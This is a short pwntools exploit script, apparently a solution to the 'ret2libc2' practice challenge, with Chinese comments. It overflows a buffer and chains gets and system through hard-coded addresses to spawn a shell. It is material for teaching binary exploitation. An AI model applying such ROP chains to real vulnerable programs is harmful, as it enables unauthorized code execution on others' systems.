from pwn import *

# 启动程序
sh = process('./ret2libc2')

gets_plt = 0x08048460
system_plt = 0x08048490
pop_ebx_ret = 0x0804843d
buf2_addr = 0x0804a080

# 构造 ROP 链
payload = flat(
    b'A' * 112,           # 偏移
    gets_plt,             # 任务 A：调用 gets
    pop_ebx_ret,          # gets 执行完返回这里
    buf2_addr,            # 传给 gets 的参数（读入到 buf2）
    system_plt,           # 任务 B：调用 system
    b'B' * 4,             # system 的假返回地址
    buf2_addr             # 传给 system 的参数（buf2 的地址）
)

# 发送 payload
sh.sendline(payload)

# 发送 /bin/sh 字符串（喂给 gets 读入）
sh.sendline(b'/bin/sh')

# 拿 shell
sh.interactive()
